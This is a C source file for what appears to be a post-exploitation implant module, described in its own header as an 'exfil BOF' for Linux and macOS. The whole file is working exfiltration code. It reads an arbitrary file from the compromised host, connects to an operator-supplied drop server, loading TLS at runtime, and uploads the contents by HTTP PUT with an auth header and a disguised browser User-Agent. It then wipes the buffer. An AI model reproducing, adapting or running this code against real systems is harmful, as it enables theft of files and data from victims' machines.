/* httpdrop_posix.c — POSIX (ELF Linux + Mach-O macOS) backend for the httpdrop
 * exfil BOF. Compiled once per target by build.sh:
 *   x86_64-linux-musl / aarch64-linux-musl -> httpdrop.elf.{x64,arm64}.o
 *   aarch64-macos                          -> httpdrop.macho.arm64.o
 *
 * libc symbols (open/read/socket/connect/getaddrinfo/dl*) resolve at load time via
 * dlsym(RTLD_DEFAULT) in the rascal loader. TLS is done by dlopen()'ing libssl at
 * runtime (OpenSSL on Linux, LibreSSL on macOS) — it is not linked into the rascal.
 *
 * Honesty: the POSIX object loaders need a cgo rascal build (bof.LoaderActive);
 * the macOS Mach-O loader is arm64-only and JIT-gated. Static/JIT-hardened hosts
 * must use the pure-Go `exfil` command instead. See README.md.
 */
#include "bofdefs.h"

/* ---- libc externs (dlsym RTLD_DEFAULT) ----------------------------------- */
extern int   open(const char *, int, ...);
extern long  read(int, void *, unsigned long);
extern long  write(int, const void *, unsigned long);
extern int   close(int);
extern long  lseek(int, long, int);
extern int   socket(int, int, int);
extern int   connect(int, const void *, unsigned int);
extern long  recv(int, void *, unsigned long, int);
extern long  send(int, const void *, unsigned long, int);
extern void *malloc(unsigned long);
extern void  free(void *);
extern void *dlopen(const char *, int);
extern void *dlsym(void *, const char *);
extern int   getaddrinfo(const char *, const char *, const void *, void **);
extern void  freeaddrinfo(void *);

#define O_RDONLY   0
#define SEEK_SET   0
#define SEEK_END   2
#define AF_UNSPEC  0
#define SOCK_STREAM 1
#define RTLD_NOW   2

/* struct addrinfo — the ai_addr / ai_canonname order differs on Darwin. */
struct addrinfo {
    int ai_flags, ai_family, ai_socktype, ai_protocol;
    unsigned int ai_addrlen;
#ifdef __APPLE__
    char *ai_canonname;
    void *ai_addr;
#else
    void *ai_addr;
    char *ai_canonname;
#endif
    struct addrinfo *ai_next;
};

/* OpenSSL/LibreSSL SSL_ctrl constants for SNI. */
#define SSL_CTRL_SET_TLSEXT_HOSTNAME 55
#define TLSEXT_NAMETYPE_host_name     0

typedef struct {
    void *lib;
    void *(*TLS_client_method)(void);
    void *(*SSL_CTX_new)(const void *);
    void *(*SSL_new)(void *);
    int   (*SSL_set_fd)(void *, int);
    long  (*SSL_ctrl)(void *, int, long, void *);
    int   (*SSL_connect)(void *);
    int   (*SSL_write)(void *, const void *, int);
    int   (*SSL_read)(void *, void *, int);
    int   (*SSL_shutdown)(void *);
    void  (*SSL_free)(void *);
    void  (*SSL_CTX_free)(void *);
} ssl_api;

static int ssl_load(ssl_api *s) {
    static const char *paths[] = {
#ifdef __APPLE__
        "/usr/lib/libssl.dylib", "libssl.dylib", "libssl.48.dylib", "libssl.46.dylib", "libssl.44.dylib",
#else
        "libssl.so.3", "libssl.so.1.1", "libssl.so",
#endif
        0
    };
    b_memset(s, 0, sizeof(*s));
    for (int i = 0; paths[i]; i++) {
        s->lib = dlopen(paths[i], RTLD_NOW);
        if (s->lib) break;
    }
    if (!s->lib) return -1;
    s->TLS_client_method = (void *(*)(void))dlsym(s->lib, "TLS_client_method");
    s->SSL_CTX_new       = (void *(*)(const void *))dlsym(s->lib, "SSL_CTX_new");
    s->SSL_new           = (void *(*)(void *))dlsym(s->lib, "SSL_new");
    s->SSL_set_fd        = (int (*)(void *, int))dlsym(s->lib, "SSL_set_fd");
    s->SSL_ctrl          = (long (*)(void *, int, long, void *))dlsym(s->lib, "SSL_ctrl");
    s->SSL_connect       = (int (*)(void *))dlsym(s->lib, "SSL_connect");
    s->SSL_write         = (int (*)(void *, const void *, int))dlsym(s->lib, "SSL_write");
    s->SSL_read          = (int (*)(void *, void *, int))dlsym(s->lib, "SSL_read");
    s->SSL_shutdown      = (int (*)(void *))dlsym(s->lib, "SSL_shutdown");
    s->SSL_free          = (void (*)(void *))dlsym(s->lib, "SSL_free");
    s->SSL_CTX_free      = (void (*)(void *))dlsym(s->lib, "SSL_CTX_free");
    if (!s->TLS_client_method || !s->SSL_CTX_new || !s->SSL_new || !s->SSL_set_fd ||
        !s->SSL_connect || !s->SSL_write || !s->SSL_read) return -1;
    return 0;
}

/* Dial host:port, return a connected fd or -1. */
static int dial(const char *host, int port) {
    char portstr[16];
    b_utoa((unsigned long long)port, portstr);
    struct addrinfo hints;
    b_memset(&hints, 0, sizeof(hints));
    hints.ai_family = AF_UNSPEC;
    hints.ai_socktype = SOCK_STREAM;
    void *res = 0;
    if (getaddrinfo(host, portstr, &hints, &res) != 0 || !res) return -1;
    int fd = -1;
    for (struct addrinfo *ai = (struct addrinfo *)res; ai; ai = ai->ai_next) {
        fd = socket(ai->ai_family, ai->ai_socktype, ai->ai_protocol);
        if (fd < 0) continue;
        if (connect(fd, ai->ai_addr, ai->ai_addrlen) == 0) break;
        close(fd);
        fd = -1;
    }
    freeaddrinfo(res);
    return fd;
}

/* Read an entire file into a malloc'd buffer; sets *outlen. Returns NULL on error. */
static unsigned char *read_file(const char *path, unsigned long long *outlen) {
    int fd = open(path, O_RDONLY);
    if (fd < 0) return 0;
    long sz = lseek(fd, 0, SEEK_END);
    if (sz < 0) { close(fd); return 0; }
    lseek(fd, 0, SEEK_SET);
    unsigned char *buf = (unsigned char *)malloc((unsigned long)sz + 1);
    if (!buf) { close(fd); return 0; }
    unsigned long long off = 0;
    while (off < (unsigned long long)sz) {
        long got = read(fd, buf + off, (unsigned long)((unsigned long long)sz - off));
        if (got <= 0) break;
        off += (unsigned long long)got;
    }
    close(fd);
    *outlen = off;
    return buf;
}

/* Build the HTTP/1.1 PUT request head into hdr (returns its length). */
static int build_head(char *hdr, const char *host, const char *path,
                      const char *secret, const char *dropname, unsigned long long clen) {
    char lenbuf[24];
    b_utoa(clen, lenbuf);
    char *p = hdr;
    p = b_append(p, "PUT ");
    p = b_append(p, path);
    p = b_append(p, " HTTP/1.1\r\nHost: ");
    p = b_append(p, host);
    p = b_append(p, "\r\nUser-Agent: Mozilla/5.0\r\nContent-Type: application/octet-stream\r\n");
    if (secret && *secret) {
        p = b_append(p, "X-Egress-Auth: ");
        p = b_append(p, secret);
        p = b_append(p, "\r\n");
    }
    p = b_append(p, "X-Drop-Name: ");
    p = b_append(p, dropname);
    p = b_append(p, "\r\nContent-Length: ");
    p = b_append(p, lenbuf);
    p = b_append(p, "\r\nConnection: close\r\n\r\n");
    return (int)(p - hdr);
}

/* Parse "HTTP/1.x NNN" from the response head; returns the numeric status or -1. */
static int parse_status(const char *resp) {
    const char *p = resp;
    if (!(p[0]=='H'&&p[1]=='T'&&p[2]=='T'&&p[3]=='P'&&p[4]=='/')) return -1;
    while (*p && *p != ' ') p++;
    while (*p == ' ') p++;
    if (p[0] < '0' || p[0] > '9') return -1;
    return (p[0]-'0')*100 + (p[1]-'0')*10 + (p[2]-'0');
}

void go(char *args, int len) {
    datap parser;
    char *url, *secret, *dropname, *file;

    BeaconDataParse(&parser, args, len);
    url      = BeaconDataExtract(&parser, 0);
    secret   = BeaconDataExtract(&parser, 0);
    dropname = BeaconDataExtract(&parser, 0);
    file     = BeaconDataExtract(&parser, 0);

    if (!url || !*url)   { BeaconPrintf(CALLBACK_ERROR, "httpdrop: missing drop url"); return; }
    if (!file || !*file) { BeaconPrintf(CALLBACK_ERROR, "httpdrop: missing target file"); return; }
    if (!dropname || !*dropname) dropname = (char *)base_name(file);

    char host[256], path[2048];
    int https = 1, port = 443;
    if (url_parse(url, host, sizeof(host), &https, &port, path, sizeof(path)) != 0) {
        BeaconPrintf(CALLBACK_ERROR, "httpdrop: bad url (need http(s)://host[:port]/path)");
        return;
    }

    unsigned long long clen = 0;
    unsigned char *data = read_file(file, &clen);
    if (!data) { BeaconPrintf(CALLBACK_ERROR, "httpdrop: cannot read '%s'", file); return; }

    int fd = dial(host, port);
    if (fd < 0) { BeaconPrintf(CALLBACK_ERROR, "httpdrop: connect %s:%d failed", host, port);
                  b_memset(data, 0, (unsigned long)clen); free(data); return; }

    static char hdr[4096];
    int hlen = build_head(hdr, host, path, secret, dropname, clen);
    char resp[1024];
    int status = -1;

    if (https) {
        ssl_api s;
        if (ssl_load(&s) != 0) {
            BeaconPrintf(CALLBACK_ERROR, "httpdrop: libssl unavailable for TLS (need libssl.so/.dylib)");
            goto done_fd;
        }
        void *ctx = s.SSL_CTX_new(s.TLS_client_method());
        if (!ctx) { BeaconPrintf(CALLBACK_ERROR, "httpdrop: SSL_CTX_new failed"); goto done_fd; }
        void *ssl = s.SSL_new(ctx);
        if (!ssl) { BeaconPrintf(CALLBACK_ERROR, "httpdrop: SSL_new failed"); s.SSL_CTX_free(ctx); goto done_fd; }
        s.SSL_set_fd(ssl, fd);
        if (s.SSL_ctrl) s.SSL_ctrl(ssl, SSL_CTRL_SET_TLSEXT_HOSTNAME, TLSEXT_NAMETYPE_host_name, host);
        if (s.SSL_connect(ssl) != 1) {
            BeaconPrintf(CALLBACK_ERROR, "httpdrop: TLS handshake to %s failed", host);
            s.SSL_free(ssl); s.SSL_CTX_free(ctx); goto done_fd;
        }
        s.SSL_write(ssl, hdr, hlen);
        unsigned long long sent = 0;
        while (sent < clen) {
            int chunk = (int)((clen - sent > 0x10000) ? 0x10000 : (clen - sent));
            int w = s.SSL_write(ssl, data + sent, chunk);
            if (w <= 0) break;
            sent += (unsigned long long)w;
        }
        int rn = s.SSL_read(ssl, resp, sizeof(resp) - 1);
        if (rn > 0) { resp[rn] = 0; status = parse_status(resp); }
        if (s.SSL_shutdown) s.SSL_shutdown(ssl);
        s.SSL_free(ssl); s.SSL_CTX_free(ctx);
    } else {
        send(fd, hdr, (unsigned long)hlen, 0);
        unsigned long long sent = 0;
        while (sent < clen) {
            long w = send(fd, data + sent, (unsigned long)(clen - sent), 0);
            if (w <= 0) break;
            sent += (unsigned long long)w;
        }
        long rn = recv(fd, resp, sizeof(resp) - 1, 0);
        if (rn > 0) { resp[rn] = 0; status = parse_status(resp); }
    }

    if (status >= 200 && status < 300) {
        BeaconPrintf(CALLBACK_OUTPUT, "httpdrop: PUT %llu bytes -> %s (HTTP %d, RAW/unsealed)", clen, host, status);
    } else {
        BeaconPrintf(CALLBACK_ERROR, "httpdrop: drop rejected (HTTP %d)", status);
    }

done_fd:
    close(fd);
    b_memset(data, 0, (unsigned long)clen); /* scrub plaintext (P4) */
    free(data);
}
